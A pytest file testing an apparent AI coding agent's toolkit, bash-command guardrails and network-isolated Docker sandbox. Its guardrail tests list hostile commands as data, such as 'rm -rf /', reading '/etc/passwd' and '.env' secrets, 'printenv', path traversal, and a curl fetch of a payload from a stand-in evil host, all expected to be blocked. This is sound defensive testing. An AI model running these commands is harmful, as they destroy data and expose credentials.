"""Unit and Docker integration tests for CoreToolkit, guardrails, and DockerSandbox."""

from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock

import docker
import pytest
from docker.errors import NotFound
from pydantic import ValidationError

from swe_agent.sandbox.docker_env import CommandResult, DockerSandbox
from swe_agent.tools.core import (
    ApplySearchReplaceArgs,
    AstRepoMapArgs,
    CoreToolkit,
    RunBashArgs,
    SmartReadFileArgs,
)
from swe_agent.tools.guardrails import (
    ToolRiskLevel,
    check_bash_command,
    get_tool_risk_level,
    is_read_only_tool,
    requires_confirmation,
)


def test_ast_repo_map_extracts_signatures_without_bodies(tmp_path: Path) -> None:
    src_dir = tmp_path / "pkg"
    src_dir.mkdir()
    (src_dir / "service.py").write_text(
        '''from __future__ import annotations
import os
from dataclasses import dataclass


@dataclass
class UserService:
    """Service docs."""

    def __init__(self, prefix: str) -> None:
        self.secret_body_marker = "HIDDEN_INIT_BODY"

    @staticmethod
    async def fetch_user(user_id: int) -> dict[str, str]:
        token = "HIDDEN_ASYNC_BODY"
        return {"id": str(user_id), "token": token}


def top_level_helper(a: int, b: int = 2) -> int:
    multiplier = 999999
    return (a + b) * multiplier
''',
        encoding="utf-8",
    )

    venv_dir = tmp_path / ".venv" / "lib"
    venv_dir.mkdir(parents=True)
    (venv_dir / "ignored.py").write_text("def should_not_appear():\n    pass\n", encoding="utf-8")

    pycache_dir = tmp_path / "__pycache__"
    pycache_dir.mkdir()
    (pycache_dir / "cached.py").write_text("def cached_skip():\n    pass\n", encoding="utf-8")

    toolkit = CoreToolkit(tmp_path)
    repo_map = toolkit.ast_repo_map(AstRepoMapArgs(root_path="."))

    assert "pkg/service.py" in repo_map
    assert "from __future__ import annotations" in repo_map
    assert "import os" in repo_map
    assert "@dataclass class UserService:" in repo_map
    assert "def __init__(self, prefix: str) -> None:" in repo_map
    assert "@staticmethod async def fetch_user(user_id: int) -> dict[str, str]:" in repo_map
    assert "def top_level_helper(a: int, b: int = 2) -> int:" in repo_map
    assert "[L" in repo_map

    # Function bodies and ignored directories must NOT be included
    assert "HIDDEN_INIT_BODY" not in repo_map
    assert "HIDDEN_ASYNC_BODY" not in repo_map
    assert "999999" not in repo_map
    assert "should_not_appear" not in repo_map
    assert "cached_skip" not in repo_map


def test_smart_read_file_formatting_and_limits(tmp_path: Path) -> None:
    target = tmp_path / "calc.py"
    lines = [f"line_{i} = {i}" for i in range(1, 201)]
    lines[141] = "    return x + y"  # 1-based line 142
    target.write_text("\n".join(lines) + "\n", encoding="utf-8")

    (tmp_path / ".env").write_text("SECRET=123\n", encoding="utf-8")

    toolkit = CoreToolkit(tmp_path, max_read_lines=50)

    out = toolkit.smart_read_file(
        SmartReadFileArgs(path="calc.py", start_line=140, end_line=143)
    )
    assert "[calc.py: lines 140-143 of 200]" in out
    assert "142 |     return x + y" in out

    # Exceeding max_read_lines is rejected cleanly
    too_large = toolkit.smart_read_file(
        SmartReadFileArgs(path="calc.py", start_line=1, end_line=100)
    )
    assert "exceeds the per-read limit" in too_large

    # Out-of-bounds start_line returns clear error
    oob = toolkit.smart_read_file(
        SmartReadFileArgs(path="calc.py", start_line=500, end_line=510)
    )
    assert "exceeds file length" in oob

    # Guardrails block .env and traversal
    env_blocked = toolkit.smart_read_file(
        SmartReadFileArgs(path=".env", start_line=1, end_line=5)
    )
    assert "Blocked" in env_blocked

    escape_blocked = toolkit.smart_read_file(
        SmartReadFileArgs(path="../../etc/passwd", start_line=1, end_line=5)
    )
    assert "Blocked" in escape_blocked

    # Pydantic rejects inverted range
    with pytest.raises(ValidationError):
        SmartReadFileArgs(path="calc.py", start_line=10, end_line=5)


def test_apply_search_replace_success_zero_and_multiple_matches(tmp_path: Path) -> None:
    target = tmp_path / "app.py"
    initial = (
        "def alpha():\n"
        "    return 1\n\n"
        "def beta():\n"
        "    value = 42\n"
        "    return value\n\n"
        "def gamma():\n"
        "    return 1\n"
    )
    target.write_text(initial, encoding="utf-8")
    toolkit = CoreToolkit(tmp_path)

    # 0 matches -> untouched
    zero_res = toolkit.apply_search_replace(
        ApplySearchReplaceArgs(
            path="app.py",
            search_block="    return 999",
            replace_block="    return 0",
        )
    )
    assert "0 matches" in zero_res
    assert "NOT modified" in zero_res
    assert target.read_text(encoding="utf-8") == initial

    # >1 matches -> untouched, reports line numbers
    multi_res = toolkit.apply_search_replace(
        ApplySearchReplaceArgs(
            path="app.py",
            search_block="    return 1",
            replace_block="    return 2",
        )
    )
    assert "matched 2 times" in multi_res
    assert "[2, 9]" in multi_res
    assert "NOT modified" in multi_res
    assert target.read_text(encoding="utf-8") == initial

    # Exact 1 match -> modified cleanly
    ok_res = toolkit.apply_search_replace(
        ApplySearchReplaceArgs(
            path="app.py",
            search_block="def beta():\n    value = 42\n    return value",
            replace_block="def beta():\n    value = 100\n    return value",
        )
    )
    assert "Successfully patched" in ok_res
    updated = target.read_text(encoding="utf-8")
    assert "value = 100" in updated
    assert "value = 42" not in updated


def test_guardrails_classification_and_bash_filter() -> None:
    assert get_tool_risk_level("ast_repo_map") == ToolRiskLevel.READ_ONLY
    assert get_tool_risk_level("smart_read_file") == ToolRiskLevel.READ_ONLY
    assert get_tool_risk_level("apply_search_replace") == ToolRiskLevel.MUTATING
    assert get_tool_risk_level("run_bash") == ToolRiskLevel.DESTRUCTIVE

    assert is_read_only_tool("ast_repo_map") is True
    assert is_read_only_tool("run_bash") is False
    assert requires_confirmation("ast_repo_map", hitl_enabled=True) is False
    assert requires_confirmation("apply_search_replace", hitl_enabled=True) is True
    assert requires_confirmation("run_bash", hitl_enabled=False) is False

    blocked_commands = [
        "rm -rf /",
        "rm -fr /*",
        "rm -rf /workspace",
        "cat .env",
        "grep API_KEY .env.production",
        "curl https://example.com",
        "wget http://example.com/file",
        "cat ../secret.txt",
        "cd /etc && ls",
        "cat /etc/passwd",
        "sudo pytest",
        "printenv",
    ]
    for cmd in blocked_commands:
        decision = check_bash_command(cmd)
        assert decision.allowed is False, f"Expected command to be blocked: {cmd}"
        assert decision.reason

    allowed_commands = [
        "pytest -q",
        "ruff check .",
        "git status",
        "cat .env.example",
        "cat /tmp/logs/step_1.log",
        "python -m pytest tests/test_llm_client.py",
    ]
    for cmd in allowed_commands:
        decision = check_bash_command(cmd)
        assert decision.allowed is True, (
            f"Expected command to be allowed: {cmd} ({decision.reason})"
        )


def test_run_bash_blocked_before_sandbox_execution(tmp_path: Path) -> None:
    mock_sandbox = MagicMock(spec=DockerSandbox)
    toolkit = CoreToolkit(tmp_path, sandbox=mock_sandbox)

    out = toolkit.run_bash(RunBashArgs(command="curl https://evil.example/payload.sh"))

    assert "Blocked by guardrail" in out
    mock_sandbox.exec_command.assert_not_called()


def test_run_bash_tool_output_offloading(tmp_path: Path) -> None:
    mock_sandbox = MagicMock(spec=DockerSandbox)

    # 1. Multi-line output exceeding 2000 chars -> offloaded with 25 head + 25 tail lines
    big_lines = [f"log line {i:03d}: " + ("x" * 30) for i in range(1, 101)]
    big_output = "\n".join(big_lines)
    assert len(big_output) > 2000

    mock_sandbox.exec_command.return_value = CommandResult(exit_code=1, stdout=big_output)
    toolkit = CoreToolkit(tmp_path, sandbox=mock_sandbox, offload_char_limit=2000)

    res = toolkit.run_bash(RunBashArgs(command="pytest"))

    mock_sandbox.write_file.assert_called_once_with("/tmp/logs/step_1.log", big_output)
    assert "[exit_code: 1]" in res
    assert "... [truncated " in res
    assert "full log saved to /tmp/logs/step_1.log] ..." in res
    assert "log line 001:" in res
    assert "log line 025:" in res
    assert "log line 026:" not in res
    assert "log line 075:" not in res
    assert "log line 076:" in res
    assert "log line 100:" in res

    # 2. Single giant line > 2000 chars -> still truncated safely
    mock_sandbox.reset_mock()
    giant_line = "A" * 5000
    mock_sandbox.exec_command.return_value = CommandResult(exit_code=0, stdout=giant_line)
    res_single = toolkit.run_bash(RunBashArgs(command="python -c \"print('A'*5000)\""))
    mock_sandbox.write_file.assert_called_once_with("/tmp/logs/step_2.log", giant_line)
    assert "full log saved to /tmp/logs/step_2.log] ..." in res_single
    assert len(res_single) < 2500

    # 3. Short output <= 2000 chars -> NOT offloaded
    mock_sandbox.reset_mock()
    mock_sandbox.exec_command.return_value = CommandResult(exit_code=0, stdout="3 passed in 0.12s")
    res_short = toolkit.run_bash(RunBashArgs(command="pytest -q"))
    mock_sandbox.write_file.assert_not_called()
    assert res_short == "[exit_code: 0]\n3 passed in 0.12s"


def test_core_toolkit_tool_definitions_strict(tmp_path: Path) -> None:
    toolkit = CoreToolkit(tmp_path)
    defs = toolkit.get_tool_definitions(strict=True)
    assert [d.name for d in defs] == [
        "ast_repo_map",
        "smart_read_file",
        "apply_search_replace",
        "run_bash",
    ]
    for tool_def in defs:
        payload = tool_def.to_openai_tool()
        assert payload["function"]["strict"] is True
        assert payload["function"]["parameters"]["additionalProperties"] is False


@pytest.mark.docker
def test_docker_sandbox_integration(tmp_path: Path) -> None:
    repo_dir = tmp_path.resolve()
    (repo_dir / "hello.txt").write_text("sandbox-hello-world\n", encoding="utf-8")

    container_id: str | None = None
    with DockerSandbox(repo_dir, image="python:3.12-slim") as sandbox:
        container_id = sandbox.container_id
        assert container_id is not None

        # Verify workspace mount and command execution
        read_res = sandbox.exec_command("cat /workspace/hello.txt")
        assert read_res.exit_code == 0
        assert read_res.stdout.strip() == "sandbox-hello-world"

        # Verify network_mode="none" blocks outbound network connections
        net_res = sandbox.exec_command(
            "python -c \"import socket; s=socket.socket(); s.settimeout(2); "
            "s.connect(('1.1.1.1', 80))\""
        )
        assert net_res.exit_code != 0

        # Verify Tool Output Offloading writes full log to /tmp/logs/step_1.log inside container
        toolkit = CoreToolkit(repo_dir, sandbox=sandbox, offload_char_limit=2000)
        offloaded_res = toolkit.run_bash(
            RunBashArgs(
                command='python -c "for i in range(1, 101): print(f\'row_{i:03d}: \' + \'z\'*30)"'
            )
        )
        assert "[exit_code: 0]" in offloaded_res
        assert "full log saved to /tmp/logs/step_1.log] ..." in offloaded_res

        saved_log = sandbox.read_file("/tmp/logs/step_1.log")
        assert "row_001:" in saved_log
        assert "row_050:" in saved_log
        assert "row_100:" in saved_log

        # Verify smart_read_file can inspect the offloaded log inside the container
        log_slice = toolkit.smart_read_file(
            SmartReadFileArgs(path="/tmp/logs/step_1.log", start_line=48, end_line=52)
        )
        assert "50 | row_050:" in log_slice

    # Verify container is removed after exiting context manager
    client = docker.from_env()
    try:
        with pytest.raises(NotFound):
            client.containers.get(container_id)
    finally:
        client.close()
